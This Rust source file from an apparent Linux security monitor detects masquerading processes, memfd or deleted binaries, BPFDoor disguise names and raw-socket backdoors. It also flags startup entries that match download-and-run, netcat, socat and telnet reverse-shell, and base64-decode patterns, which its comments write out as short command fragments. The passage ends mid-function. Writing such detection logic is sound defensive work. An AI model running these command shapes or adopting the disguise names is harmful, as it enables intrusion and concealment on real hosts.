// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Signs that a running process is hiding what it is: a user process dressed as a kernel
//! thread, a program that runs from memory, a temporary directory or a file deleted after it
//! started, and raw or packet sockets that let a program read traffic without a listening
//! port (the "magic packet" backdoors). Each sign names its ATT&CK technique where one fits.
//!
//! | Sign | Read from | Reference |
//! |---|---|---|
//! | kernel-thread name, PF_KTHREAD (0x00200000) clear | /proc/PID/stat field 9 (flags), cmdline, comm | include/linux/sched.h; proc_pid_stat(5); ATT&CK T1036.004 (KV Botnet as `[kworker/0:1]`) |
//! | program from memfd_create | /proc/PID/exe → `/memfd:NAME (deleted)` | ATT&CK T1620; PUMAKIT's `/memfd:wpn` (Elastic Security Labs) |
//! | program in /tmp, /var/tmp, /dev/shm | /proc/PID/exe | BPFDoor runs from /dev/shm (Sandfly, Elastic) |
//! | program deleted after start, nothing in its place | /proc/PID/exe → `... (deleted)` | ATT&CK T1070.004 |
//! | packet or raw socket | /proc/net/packet, /proc/net/raw, raw6 inodes; /proc/PID/fd | ATT&CK T1205.002 (BPFDoor) |
//!
//! Limits: a kernel rootkit answers every one of these reads and can hide from all of them;
//! these catch what userland implants and careless kernel ones leave in plain view.

use std::collections::{BTreeMap, HashMap, HashSet};
use std::sync::Mutex;

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::Level;

/// One sign on one process.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Sign {
    /// How much it matters.
    pub level: Level,
    /// The ATT&CK technique, when one fits.
    pub attack: &'static str,
    /// What was found, in words.
    pub what: String,
}

/// The kernel's flag for a kernel thread (include/linux/sched.h).
const PF_KTHREAD: u64 = 0x0020_0000;

/// Names that kernel threads use; a user process with one is dressed up as one. The watchdog's
/// thread is `watchdogd` (drivers/watchdog/watchdog_dev.c), `watchdog/N` before 4.19: the bare
/// word is a daemon's, Debian's watchdog and Proxmox VE's watchdog-mux
/// (<https://sources.debian.org/src/watchdog/>,
/// <https://github.com/proxmox/pve-ha-manager/blob/master/debian/watchdog-mux.service>).
const KTHREAD_NAMES: [&str; 18] = [
    "kworker", "ksoftirqd", "kthreadd", "migration/", "rcu_", "kswapd", "jbd2/", "irq/", "watchdog/", "kauditd", "khugepaged", "kcompactd", "kblockd", "kdevtmpfs", "cpuhp/", "khungtaskd", "oom_reaper", "writeback",
];

/// Programs that hold packet or raw sockets for a living (DHCP clients, wireless and VRRP
/// daemons, packet capture, ping): their sockets are information, not a finding.
const RAW_OK: [&str; 22] = [
    "dhclient", "dhcpcd", "systemd-network", "NetworkManager", "wpa_supplicant", "hostapd", "lldpd", "keepalived", "tcpdump", "dumpcap", "tshark", "zeek", "suricata", "snort", "arping", "ping", "ping6", "fping", "udhcpc", "dnsmasq", "cilium-agent", "ladvd",
];

/// Whether a program (its comm) holds packet or raw sockets for a living (RAW_OK).
pub fn raw_ok(comm: &str) -> bool {
    RAW_OK.iter().any(|n| comm.starts_with(n))
}

/// Whether a process runs the very file that this program runs (device and inode of /proc/PID/exe): the panel, a
/// command of it, or the process without rights that reads its packets. A name proves nothing, anybody can
/// take it; and a copy of the file, or another version of it, isn't this one.
pub fn runs_us(root: &Root, pid: u32) -> bool {
    use std::os::unix::fs::MetadataExt;
    let file = |who: &str| std::fs::metadata(root.p(&format!("/proc/{who}/exe"))).ok().map(|m| (m.dev(), m.ino()));
    file(&pid.to_string()).is_some_and(|f| Some(f) == file("self"))
}

/// BPFDoor's disguises: the command line it gives itself, one of ten at random (Sandfly
/// Security's analysis), and Elastic's YARA rule's tty6 variant.
pub const BPFDOOR_NAMES: [&str; 11] = [
    "/sbin/udevd -d",
    "/sbin/mingetty /dev/tty7",
    "/sbin/mingetty /dev/tty6",
    "/usr/sbin/console-kit-daemon --no-daemon",
    "hald-addon-acpi: listening on acpi kernel interface /proc/acpi/event",
    "dbus-daemon --system",
    "hald-runner",
    "pickup -l -t fifo -u",
    "avahi-daemon: chroot helper",
    "/sbin/auditd -n",
    "/usr/lib/systemd/systemd-journald",
];

/// The program a command line names: its first word's last path part, without a trailing ":".
fn named_program(cmd: &str) -> &str {
    let w = cmd.split_whitespace().next().unwrap_or("");
    w.rsplit('/').next().unwrap_or(w).trim_end_matches(':')
}

/// Whether a file name is glibc's dynamic loader (ld-linux-x86-64.so.2, ld-linux-aarch64.so.1,
/// ld-linux.so.2, ld64.so.2, ld.so).
fn is_loader(name: &str) -> bool {
    name.starts_with("ld-linux") || name.starts_with("ld64.so") || name == "ld.so"
}

/// Whether a path has a component made of dots and spaces only, past "." and "..": "...",
/// ". ", " ": directories named to be overlooked in a listing.
fn dotty(path: &str) -> bool {
    path.split('/').any(|c| !c.is_empty() && c != "." && c != ".." && c.chars().all(|ch| ch == '.' || ch == ' '))
}

/// The directories a program shouldn't run from.
pub(crate) const TEMP: [&str; 4] = ["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];

/// Socket inodes of packet and raw sockets, with the kind: from /proc/net/packet (the inode is
/// the last column) and /proc/net/raw and raw6 (the tenth).
pub fn raw_sockets(root: &Root) -> BTreeMap<u64, &'static str> {
    let mut m = BTreeMap::new();
    if let Some(t) = root.read_string("/proc/net/packet") {
        for l in t.lines().skip(1) {
            if let Some(i) = l.split_whitespace().last().and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                m.insert(i, "packet");
            }
        }
    }
    for f in ["/proc/net/raw", "/proc/net/raw6"] {
        if let Some(t) = root.read_string(f) {
            for l in t.lines().skip(1) {
                if let Some(i) = l.split_whitespace().nth(9).and_then(|x| x.parse::<u64>().ok()).filter(|i| *i != 0) {
                    m.insert(i, "raw");
                }
            }
        }
    }
    m
}

/// Signs kept between samples, by (PID, start time): a process's signs rarely change, and
/// working them out reads every open file it has (for raw sockets), so a sample works them out
/// only for processes it hasn't seen, and every [`REDO_EVERY`]th sample for all of them again (a
/// raw socket opened later still shows within half a minute at the panel's 2 s sample rate).
static CACHE: Mutex<Option<(u32, SignMap)>> = Mutex::new(None);

/// Signs by (PID, start time).
type SignMap = HashMap<(i32, u64), Vec<Sign>>;

/// How many samples a cached sign lasts.
const REDO_EVERY: u32 = 15;

/// The signs for a whole sample of processes (pid, start time), from the cache where it has
/// them: one call per sample, so the cache can count samples and drop processes that are gone.
pub fn signs_for(root: &Root, procs: &[(i32, u64)], raw: &BTreeMap<u64, &'static str>) -> HashMap<i32, Vec<Sign>> {
    let mut guard = CACHE.lock().unwrap_or_else(|e| e.into_inner());
    let (count, map) = guard.get_or_insert_with(|| (0, HashMap::new()));
    *count += 1;
    if *count % REDO_EVERY == 0 {
        map.clear();
    }
    let live: HashSet<(i32, u64)> = procs.iter().copied().collect();
    map.retain(|k, _| live.contains(k));
    procs.iter().map(|&(pid, start)| (pid, map.entry((pid, start)).or_insert_with(|| signs(root, pid, raw)).clone())).collect()
}

/// The signs on process `pid`. `raw` comes from [`raw_sockets`]; the process's own files are
/// read here. Unreadable files (another user's process without root) give no sign.
pub fn signs(root: &Root, pid: i32, raw: &BTreeMap<u64, &'static str>) -> Vec<Sign> {
    let mut v = Vec::new();
    let Some(stat) = root.read_string(&format!("/proc/{pid}/stat")) else { return v };
    let (Some(open), Some(close)) = (stat.find('('), stat.rfind(')')) else { return v };
    let comm = stat[open + 1..close].to_string();
    let rest: Vec<&str> = stat[close + 1..].split_whitespace().collect();
    let state = rest.first().copied().unwrap_or("");
    let flags: u64 = rest.get(6).and_then(|f| f.parse().ok()).unwrap_or(0);
    if flags & PF_KTHREAD != 0 || state == "Z" {
        return v;
    }
    let (cmdline, _) = crate::sys::proc::strings(root.p(&format!("/proc/{pid}/cmdline")), crate::sys::proc::ARGS_MAX).unwrap_or_default();
    let cmd = String::from_utf8_lossy(&cmdline).replace('\0', " ").trim().to_string();
    let exe_link = std::fs::read_link(root.p(&format!("/proc/{pid}/exe"))).ok().map(|t| t.to_string_lossy().to_string());
    // 1. a user process dressed as a kernel thread
    let kname = |s: &str| {
        let s = s.trim_start_matches('[');
        // a daemon of that name, run from a file of that name, hides nothing
        let watchdogd = s.split([' ', ']']).next() == Some("watchdogd") && !exe_link.as_deref().is_some_and(|e| e.ends_with("/watchdogd"));
        watchdogd || KTHREAD_NAMES.iter().any(|k| s.starts_with(k))
    };
    if (cmd.starts_with('[') && cmd.ends_with(']')) || kname(&comm) || kname(&cmd) {
        v.push(Sign { level: Level::Alert, attack: "T1036.004", what: format!("named like a kernel thread ({}) but is a user process: kernel threads have the PF_KTHREAD flag and no program file", if cmd.is_empty() { comm.clone() } else { cmd.clone() }) });
    } else if cmd.is_empty() {
        v.push(Sign { level: Level::Review, attack: "T1036", what: "its command line is empty: it erased its own arguments, which hides what it was started as".into() });
    }
    // 2. where its program is
    let mut exe_bad = false;
    if let Some(exe) = exe_link.clone() {
        let path = exe.trim_end_matches(" (deleted)");
        if exe.starts_with("/memfd:") {
            if !exe.contains("runc_cloned") {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1620", what: format!("its program runs from memory ({path}): created with memfd_create, it has no file on disk") });
            }
        } else if TEMP.iter().any(|d| path.starts_with(d)) {
            exe_bad = true;
            v.push(Sign { level: Level::Alert, attack: "", what: format!("its program runs from a temporary directory ({path})") });
        } else if dotty(path) {
            exe_bad = true;
            v.push(Sign { level: Level::Alert, attack: "T1564.001", what: format!("its program is in a directory named with dots and spaces only ({path}): a name made to be overlooked") });
        } else if exe.ends_with(" (deleted)") {
            if root.exists(path) {
                v.push(Sign { level: Level::Info, attack: "", what: format!("{path} was replaced on disk after it started (an upgrade): it runs the old version until restarted") });
            } else {
                exe_bad = true;
                v.push(Sign { level: Level::Alert, attack: "T1070.004", what: format!("its program was deleted after it started ({path}): nothing on disk to inspect") });
            }
        }
    }
    // 3. what it says it is against what it runs: BPFDoor's disguises, argv[0] naming another
    // file than the running one, and a program started through the loader directly
    if let Some(exe) = &exe_link {
        let path = exe.trim_end_matches(" (deleted)");
        let base = path.rsplit('/').next().unwrap_or(path);
        let args: Vec<String> = cmdline.split(|&c| c == 0).filter(|a| !a.is_empty()).map(|a| String::from_utf8_lossy(a).into_owned()).collect();
        if BPFDOOR_NAMES.contains(&cmd.as_str()) && named_program(&cmd) != base {
            v.push(Sign { level: Level::Alert, attack: "T1036.005", what: format!("calls itself \"{cmd}\", one of BPFDoor's disguises, and runs {path}") });
        } else if is_loader(base) {
            let prog = args.iter().skip(1).find(|a| !a.starts_with('-')).cloned().unwrap_or_default();
            v.push(Sign { level: Level::Review, attack: "T1036.005", what: format!("started through the dynamic loader directly ({path} {prog}): that runs a program from a noexec mount and leaves the loader, not the program, in /proc/PID/exe") });
        } else if let Some(a0) = args.first().filter(|a| a.starts_with('/') && !a.starts_with("/proc/")) {
            use std::os::unix::fs::MetadataExt;
            let file = |p: String| std::fs::metadata(root.p(&p)).ok().map(|m| (m.dev(), m.ino()));
            // a program that writes its title there puts more behind its path, in the same argument
            // ("/usr/bin/redis-server 127.0.0.1:6379")
            let a0 = match a0.split_once(' ') {
                Some((path, _)) if file(format!("/proc/{pid}/root{a0}")).is_none() => path,
                _ => a0.as_str(),
            };
            let named = file(format!("/proc/{pid}/root{a0}"));
            let running = file(format!("/proc/{pid}/exe"));
            // a daemon that has shut itself into an empty directory (chroot(2): HAProxy, OpenNTPD, a
            // name server) was started before that: the name is right where its parent looks, or here
            let parent = rest.get(1).and_then(|p| p.parse::<i32>().ok()).unwrap_or(0);
            let outside = || running.is_some() && (file(format!("/proc/{parent}/root{a0}")) == running || file(a0.to_string()) == running);
            let upgraded = exe.ends_with(" (deleted)") && a0.rsplit('/').next() == Some(base);
            if running.is_some() && named != running && !upgraded && !outside() {
                let what = match named.or_else(|| file(a0.to_string())) {
                    Some(_) => format!("its argv[0] names {a0}, a different file from the program it runs ({path})"),
                    None => format!("its argv[0] names {a0}, which doesn't exist; it runs {path}"),
                };
                v.push(Sign { level: if exe_bad { Level::Alert } else { Level::Review }, attack: "T1036.005", what });
            }
        }
    }
    // 4. packet and raw sockets
    if !raw.is_empty() {
        let dir = format!("/proc/{pid}/fd");
        let mut kinds: Vec<&str> = Vec::new();
        for fd in root.list(&dir) {
            if let Ok(t) = std::fs::read_link(root.p(&format!("{dir}/{fd}"))) {
                let t = t.to_string_lossy().to_string();
                if let Some(i) = t.strip_prefix("socket:[").and_then(|r| r.strip_suffix(']')).and_then(|i| i.parse::<u64>().ok())
                    && let Some(k) = raw.get(&i)
                    && !kinds.contains(k)
                {
                    kinds.push(k);
                }
            }
        }
        if !kinds.is_empty() {
            let ours = runs_us(root, pid as u32);
            let known = ours || raw_ok(&comm);
            let level = if exe_bad { Level::Alert } else if known { Level::Info } else { Level::Review };
            v.push(Sign {
                level,
                attack: "T1205.002",
                what: format!(
                    "holds a {} socket: it sees network traffic without listening on a port{}",
                    kinds.join(" and "),
                    if ours {
                        " (ctrlpanel's own: Network › Capture, net capture, or Connections looking closer)"
                    } else if known {
                        " (expected for this program)"
                    } else { "; backdoors such as BPFDoor wait for a magic packet this way" }
                ),
            });
        }
    }
    v
}

/// The worst level among signs.
pub fn worst(v: &[Sign]) -> Option<Level> {
    v.iter().map(|s| s.level).min_by_key(|l| match l {
        Level::Alert => 0,
        Level::Review => 1,
        Level::Info => 2,
    })
}

/// Hidden directories that hold ordinary per-user configuration: not a sign by themselves.
pub(crate) const USUAL_DOT: [&str; 8] = [".config", ".local", ".ssh", ".bashrc", ".profile", ".bash_profile", ".zshrc", ".xprofile"];

/// The basename of a path.
pub(crate) fn base(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Shells: the first word after their options is a script, and what follows -c is a command.
pub(crate) const SHELLS: [&str; 8] = ["sh", "bash", "dash", "zsh", "ksh", "ash", "source", "."];
/// Interpreters: the first word after their options is a script, unless an option gives the code
/// itself (-c, -e, -E, -m).
pub(crate) const INTERPRETERS: [&str; 9] = ["python", "perl", "ruby", "php", "node", "nodejs", "lua", "tclsh", "pypy"];
/// Programs that start another one: what follows their options is a command (for run-parts, the
/// directory whose files it runs). With each, the options that take a value of their own
/// (`nice -n 10 CMD`), from their manuals.
pub(crate) const STARTERS: [(&str, &str); 31] = [
    ("exec", "a"), ("eval", ""), ("command", ""), ("time", "fo"), ("nohup", ""), ("setsid", ""), ("env", "uC"), ("sudo", "ugpCrtTUDRh"), ("doas", "uC"), ("su", "gGsw"), ("runuser", "ugGsw"),
    ("timeout", "sk"), ("nice", "n"), ("ionice", "cn"), ("chrt", "TPD"), ("taskset", ""), ("stdbuf", "ioe"), ("xargs", "InPdELsa"), ("flock", "wE"), ("chroot", ""), ("busybox", ""),
    ("systemd-run", "upEHM"), ("systemd-cat", "tp"), ("setpriv", ""), ("unshare", "SGRw"), ("nsenter", "tSG"), ("strace", "oepsuEabIOSPX"), ("ltrace", "oepsuaAFlnwx"), ("watch", "n"),
    ("run-parts", "a"), ("ld.so", ""),
];
/// Their long options that take a value as the next word; the first six are the loader's (ld.so(8)).
pub(crate) const VALUED: [&str; 11] = ["--library-path", "--preload", "--audit", "--argv0", "--inhibit-rpath", "--glibc-hwcaps-prepend", "--target", "--propagation", "--signal", "--reuid", "--regid"];
/// Shell words a command may follow.
const KEYWORDS: [&str; 9] = ["if", "then", "else", "elif", "do", "while", "until", "!", "{"];

/// The words of a command line that are programs or scripts it runs, those with a path, in
/// order: the first of each command, and what a shell, an interpreter or a starter is given
/// (`/usr/bin/env A=1 nice -n 5 /bin/sh /usr/lib/x` runs env, sh and /usr/lib/x). Arguments
/// aren't: `rm -f /tmp/x` runs nothing in /tmp. Only the first [`JUDGED`] bytes are read.
pub fn programs(cmd: &str) -> Vec<String> {
    /// What the next word is.
    enum At {
        /// A command, for a starter's name its own options first.
        Command(&'static str, &'static str),
        /// A shell's or interpreter's options, then its script.
        Script(bool),
        /// Arguments.
        Args,
        /// find's, among them -exec.
        Find,
    }
    let start = || At::Command("", "");
    let mut v = Vec::new();
    // each command on its own; $( ), ` ` and <( ) start one inside another
    let mut t = start_of(cmd).replace("\\\n", " ");
    for sep in ["&&", "|", ";", "`", "$(", "<(", ">(", "\n"] {
        t = t.replace(sep, " ; ");
    }
    // a lone & too, but not the one of 2>&1 or &>file
    let c: Vec<char> = t.chars().collect();
    let near = |i: Option<usize>| i.and_then(|i| c.get(i)).is_some_and(|c| matches!(c, '>' | '<'));
    let t: String = c.iter().enumerate().map(|(i, x)| if *x == '&' && !near(i.checked_sub(1)) && !near(Some(i + 1)) { " ; ".to_string() } else { x.to_string() }).collect();
    let mut at = start();
    let mut skip = false;
    // where a cd went, for the ./x and `sh x` after it
    let (mut cd, mut to_cd) = (String::new(), false);
    for raw in t.split_whitespace() {
        // without quotes and a redirection written onto it (x>/dev/null)
        let w = raw.trim_matches(['"', '\'', '(', ')']);
        let w = w.split(['<', '>']).next().unwrap_or(w).trim_end_matches('&').trim_start_matches('\\');
        if raw == ";" {
            at = start();
            skip = false;
            continue;
        }
        if std::mem::take(&mut skip) || w.is_empty() {
            continue;
        }
        // the options that take a value, when W is one of them on its own (-n 5, not -n5)
        let valued = |opts: &str| w.len() == 2 && w.starts_with('-') && opts.contains(&w[1..]);
        let is_command = match at {
            At::Args => false,
            At::Find => {
                if matches!(w, "-exec" | "-execdir" | "-ok" | "-okdir") {
                    at = start();
                }
                false
            }
            At::Script(shell) => match w.strip_prefix(['-', '+']) {
                // sh -c "cmd": a command follows; python -c "code": nothing here to judge
                Some(o) if shell && !o.starts_with('-') && o.contains('c') => {
                    at = start();
                    false
                }
                Some(o) if !shell && o.len() == 1 && "cemE".contains(o) => {
                    at = At::Args;
                    false
                }
                // bash -o pipefail, python -W ignore
                Some(o) => {
                    skip = ["o", "O", "W", "X"].contains(&o);
                    false
                }
                None => true,
            },
            At::Command(name, opts) => {
                let assignment = !w.starts_with('/') && w.contains('=');
                if valued(opts) || VALUED.contains(&w) {
                    skip = true;
                    false
                } else if w.starts_with('-') || assignment || KEYWORDS.contains(&w) {
                    // su USER -c CMD: the user is no command, what follows -c is
                    if w == "-c" && matches!(name, "su" | "runuser") {
                        at = start();
                    }
                    false
                } else {
                    match name {
                        // the lock file, the new root: the command comes after it
                        "flock" | "chroot" => {
                            at = start();
                            false
                        }
                        "su" | "runuser" => w.starts_with('/'),
                        // timeout 10s, chrt 50, taskset 0x3
                        "timeout" | "chrt" | "taskset" => !w.starts_with(|c: char| c.is_ascii_digit()),
                        _ => true,
                    }
                }
            }
        };
        // no longer than a path can be (PATH_MAX), as it goes in front of each program after it
        if std::mem::take(&mut to_cd) && w.starts_with('/') && w.len() < 4096 {
            cd = w.to_string();
        }
        if is_command {
            if w.starts_with('/') {
                v.push(w.to_string());
            } else if !cd.is_empty() && (w.starts_with("./") || matches!(at, At::Script(_))) {
                v.push(format!("{cd}/{}", w.trim_start_matches("./")));
            }
            to_cd = w == "cd";
            let b = base(w);
            // python3.12, perl5.36: the name without its version
            let name = b.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
            let name = if name.is_empty() { b } else { name };
            at = if matches!(at, At::Script(_)) {
                At::Args
            } else if b == "find" {
                At::Find
            } else if let Some((n, o)) = STARTERS.iter().find(|(n, _)| *n == b || (*n == "ld.so" && is_loader(b))) {
                At::Command(n, o)
            } else if SHELLS.contains(&b) {
                At::Script(true)
            } else if INTERPRETERS.contains(&name) {
                At::Script(false)
            } else {
                At::Args
            };
        }
    }
    v
}

/// The most of one command or script that is judged. Anybody can write a line of any length into
/// their crontab or autostart files, which root's audit reads.
pub(crate) const JUDGED: usize = 128 * 1024;

/// The first [`JUDGED`] bytes of a text.
pub(crate) fn start_of(text: &str) -> &str {
    let mut end = text.len().min(JUDGED);
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    &text[..end]
}

/// Whether a word names one of the shells or, with nothing after it to run, an interpreter that
/// takes its program from the pipe: `| python3` and `| python3 -` do, `| python3 -m json.tool`
/// and `| perl -ne '...'` read data.
pub(crate) fn takes_code(words: &[&str]) -> bool {
    let mut w = words.iter().skip_while(|w| w.starts_with('-') || w.contains('=') || STARTERS.iter().any(|(n, _)| *n == base(w)));
    let Some(name) = w.next().map(|w| base(w.trim_matches(['"', '\'', ')', ';', '&', '`']))) else { return false };
    let bare = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    SHELLS.contains(&name) || matches!(name, "$shell" | "${shell}") || (INTERPRETERS.contains(&bare) && w.next().is_none_or(|a| *a == "-" || a.starts_with(['>', '&', ';', ')', '2', '1'])))
}

/// Whether what one command of a pipeline writes, `from` says which, goes into a shell or an
/// interpreter as its program, straight or through others (`| base64 -d | sh`).
fn piped_to_code(line: &str, from: impl Fn(&str) -> bool) -> bool {
    line.split('|').skip_while(|s| !from(s)).skip(1).any(|s| takes_code(&s.split_whitespace().collect::<Vec<_>>()))
}

/// The commands of `t` one by one, pipelines whole: || is an alternative, not a pipe.
fn commands(t: &str) -> String {
    t.replace("||", ";").replace("&&", ";")
}

/// The files with a full path that a pipeline with a download in it writes: what -o, -O, -P (with
/// the URL's last part) and tee name, and where > goes.
fn files_saved(line: &str) -> Vec<String> {
    let mut v: Vec<String> = Vec::new();
    let (mut dir, mut urls) = ("", Vec::new());
    let mut before = "";
    for w in line.split([' ', '|']).map(|w| w.trim_matches(['"', '\'', '(', ')'])).filter(|w| !w.is_empty()) {
        if w.contains("://") {
            urls.push(base(w.split(['?', '#']).next().unwrap_or(w)));
        }
        let option = before.starts_with('-') && !before.starts_with("--");
        let named = if let Some((_, to)) = w.rsplit_once('>') {
            to
        } else if before.ends_with('>') || (option && before.ends_with('o')) || matches!(before, "tee" | "--output" | "--output-document") {
            w
        } else {
            w.strip_prefix("--output=").or(w.strip_prefix("--output-document=")).or(w.strip_prefix("-o")).unwrap_or("")
        };
        if named.starts_with('/') && !named.starts_with("/dev/") {
            v.push(named.to_string());
        }
        if (before == "-p" || before == "--directory-prefix") && w.starts_with('/') && w.len() < 4096 {
            dir = w.trim_end_matches('/');
        }
        before = w;
    }
    if !dir.is_empty() {
        v.extend(urls.iter().take(16).map(|u| format!("{dir}/{u}")));
    }
    v
}

/// Whether `t` (single spaces, lower case) downloads something and runs it: curl or wget piped
/// to a shell or interpreter, substituted into one (`bash -c "$(curl ...)"`, `bash <(curl ...)`,
/// eval, source), or a file it saved run afterwards, by its path (`curl -o /opt/x URL; /opt/x`) or
/// by name (`wget URL/x; chmod +x x; ./x`). `X=$(curl ...)`, `diff <(curl ...)` and
/// `curl ... | sha256sum` only read.
fn download_and_run(t: &str) -> bool {
    let fetches = |s: &str| s.split([' ', '(', '`', '"', '\'', ';', '&', '|']).any(|w| matches!(base(w), "curl" | "wget"));
    if !fetches(t) {
        return false;
    }
    let mut paths = HashSet::new();
    for line in commands(t).split(';') {
        if piped_to_code(line, fetches) || (!paths.is_empty() && programs(line).iter().any(|p| paths.contains(p))) {
            return true;
        }
        if fetches(line) {
            paths.extend(files_saved(line));
        }
    }
    for open in ["$(", "`", "<("] {
        for (i, _) in t.match_indices(open) {
            // its first word, if that isn't too long to be a program's path
            let inside = t[i + open.len()..].trim_start();
            let Some(end) = inside.char_indices().take(256).find(|(_, c)| *c == ' ').map(|(i, _)| i) else { continue };
            if !matches!(base(&inside[..end]), "curl" | "wget") {
                continue;
            }
            // what the substitution is given to: the word before it, or before its -c
            let mut before = t[..i].trim_end_matches(['"', '\'', ' ']).rsplit(' ').map(|w| w.trim_start_matches(['"', '\'', '(', ';', '&']));
            let mut w = before.next().unwrap_or("");
            while w.starts_with('-') {
                w = before.next().unwrap_or("");
            }
            let name = base(w).trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
            if SHELLS.contains(&base(w)) || INTERPRETERS.contains(&name) || base(w) == "eval" {
                return true;
            }
        }
    }
    // the names it saves: the URL's last part, and the value of -o or -O
    let words: Vec<&str> = t.split([' ', ';', '&', '|']).map(|w| w.trim_matches(['"', '\'', '(', ')'])).filter(|w| !w.is_empty()).collect();
    let mut saved: HashSet<&str> = HashSet::new();
    for (i, w) in words.iter().enumerate() {
        if w.contains("://") {
            saved.insert(base(w.split(['?', '#']).next().unwrap_or(w)));
        } else if i > 0 && matches!(words[i - 1], "-o" | "--output" | "--output-document") {
            saved.insert(base(w));
        }
        let ran = w.starts_with("./") || (i > 0 && SHELLS.contains(&base(words[i - 1])));
        if ran && !base(w).is_empty() && saved.contains(&base(w)) {
            return true;
        }
    }
    false
}

/// Whether one command (a pipeline whole) gives a shell to the network: netcat told to run a
/// program (-e, ncat's --exec and --sh-exec; `rsync -e ssh` isn't netcat), an interactive shell in
/// a pipe with netcat, telnet or `openssl s_client`, what one of these receives from another
/// machine piped into a shell, or socat running one.
fn network_shell(line: &str) -> bool {
    let words = |s: &str| s.split([' ', '|', '&', '(', '"', '\'']).filter(|w| !w.is_empty()).map(str::to_string).collect::<Vec<_>>();
    let netcat = |w: &str| matches!(base(w), "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd");
    let connects = |w: &str| netcat(w) || matches!(base(w), "telnet" | "s_client");
    let shell = |w: &str| SHELLS[..6].contains(&base(w));
    let all = words(line);
    let (mut in_netcat, mut after_shell, mut interactive) = (false, false, false);
    for w in &all {
        if netcat(w) {
            in_netcat = true;
        } else if w.starts_with('/') {
            in_netcat = false;
        } else if in_netcat && (w.starts_with("--exec") || w.starts_with("--sh-exec") || (w.starts_with('-') && !w.starts_with("--") && w.ends_with('e'))) {
            return true;
        }
        let option = w.starts_with('-');
        interactive |= after_shell && option && !w.starts_with("--") && w.contains('i');
        after_shell = shell(w) || (after_shell && option);
    }
    // cloud-init's units run what `nc -U /run/cloud-init/share/x.sock` says: a socket file is this
    // machine's. Nothing but paths, and the seconds -w and -q want, may stand there (the text is in
    // lower case, so -u is -U or UDP, which needs an address)
    let local = |s: &str| {
        let (mut before, mut unix, mut path) = (String::new(), false, false);
        for w in words(s).into_iter().skip_while(|w| !netcat(w)).skip(1) {
            if w == "--unixsock" || (w.starts_with('-') && !w.starts_with("--") && !w.contains('x')) {
                unix |= w.contains('u');
            } else if w.starts_with('/') {
                path = true;
            } else if !(matches!(before.as_str(), "-w" | "-q") && w.bytes().all(|b| b.is_ascii_digit())) {
                return false;
            }
            before = w;
        }
        unix && path
    };
    if all.iter().any(|w| connects(w)) && (interactive || piped_to_code(line, |s| words(s).iter().any(|w| connects(w)) && !local(s))) {
        return true;
    }
    // EXEC:'/bin/sh -li',pty: the program ends at a blank, a comma or a quote
    all.iter().any(|w| base(w) == "socat")
        && ["exec:", "system:"].iter().any(|k| {
            line.match_indices(k).any(|(i, _)| {
                let program: String = line[i + k.len()..].trim_start_matches(['"', '\'']).chars().take(256).take_while(|c| !matches!(c, ' ' | ',' | '"' | '\'')).collect();
                shell(&program)
            })
        })
}

/// Whether a command of a pipeline decodes text into something else: openssl's base64, xxd -r,
/// base32 -d, uudecode.
fn decodes_text(stage: &str) -> bool {
    let w: Vec<&str> = stage.split([' ', '(', '"', '\'']).filter(|w| !w.is_empty()).collect();
    let has = |n: &str| w.iter().any(|w| base(w) == n);
    let option = |c: char| w.iter().any(|w| w.starts_with('-') && !w.starts_with("--") && w.contains(c));
    (has("openssl") && w.contains(&"-d") && w.iter().any(|w| matches!(*w, "base64" | "-base64" | "-a"))) || (has("xxd") && option('r')) || (has("base32") && (option('d') || w.iter().any(|w| w.starts_with("--d")))) || has("uudecode")
}

/// A text as the signs are looked for in it: one command a line, but for the lines a backslash
/// joins; one space between words, so that "base64  -d" is no way around; lower case.
fn plain_commands(text: &str) -> String {
    start_of(text).replace("\\\n", " ").replace('\n', " ; ").to_lowercase().split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Whether base64 decodes something in `t`: -d among its options, whole or in a cluster.
fn decodes_base64(t: &str) -> bool {
    let words: Vec<&str> = t.split([' ', '|', ';', '(', '"', '\'']).filter(|w| !w.is_empty()).collect();
    let decodes = |w: &str| w.starts_with("--d") || (w.starts_with('-') && !w.starts_with("--") && w.contains('d'));
    words.iter().enumerate().any(|(i, w)| base(w) == "base64" && words[i + 1..].iter().take_while(|o| o.starts_with('-')).any(|o| decodes(o)))
}

/// Signs on a startup item, from its command, file and detail text: a program in a temporary
/// or unusual hidden directory, or the shapes of a download-and-run or a reverse shell
/// (ATT&CK T1053.003 for cron, T1546.004 for shell profiles, T1059.004 for the shell, T1105 for
/// what it fetches). The time it takes grows with the text's length, and the text is judged to
/// [`JUDGED`] bytes: a longer one is a sign too.
pub fn startup_signs(text: &str) -> Vec<String> {
    let mut v = Vec::new();
    let t = plain_commands(text);
    // cd /tmp, then ./x: after the first cd is after every other too
    let cd_temp = TEMP.iter().any(|d| {
        let d = d.trim_end_matches('/');
        let first = t.match_indices(&format!("cd {d}")).map(|(i, m)| &t[i + m.len()..]).find(|r| r.starts_with([';', ' ', '&', '|', '/']));
        first.is_some_and(|r| r.split([' ', ';', '&', '|']).any(|w| w.starts_with("./")))
    });
    if cd_temp || TEMP.iter().any(|d| t.contains(d)) {
        v.push("runs something from a temporary directory (/tmp, /var/tmp, /dev/shm)".to_string());
    }
    // a path component that starts with a dot and isn't one of the usual ones
    let odd_dot = t.split(|c: char| c.is_whitespace() || c == '"' || c == '\'' || c == '=').filter(|w| w.starts_with('/')).any(|w| {
        w.split('/').any(|seg| seg.len() > 1 && seg.starts_with('.') && seg != ".." && !USUAL_DOT.contains(&seg) && !seg.starts_with(".config"))
    });
    if odd_dot {
        v.push("uses a hidden directory or file (a name starting with a dot)".to_string());
    }
    if download_and_run(&t) {
        v.push("downloads something and runs it straight away (curl or wget into a shell)".to_string());
    }
    if decodes_base64(&t) {
        v.push("decodes base64 to run it: a way to hide a command".to_string());
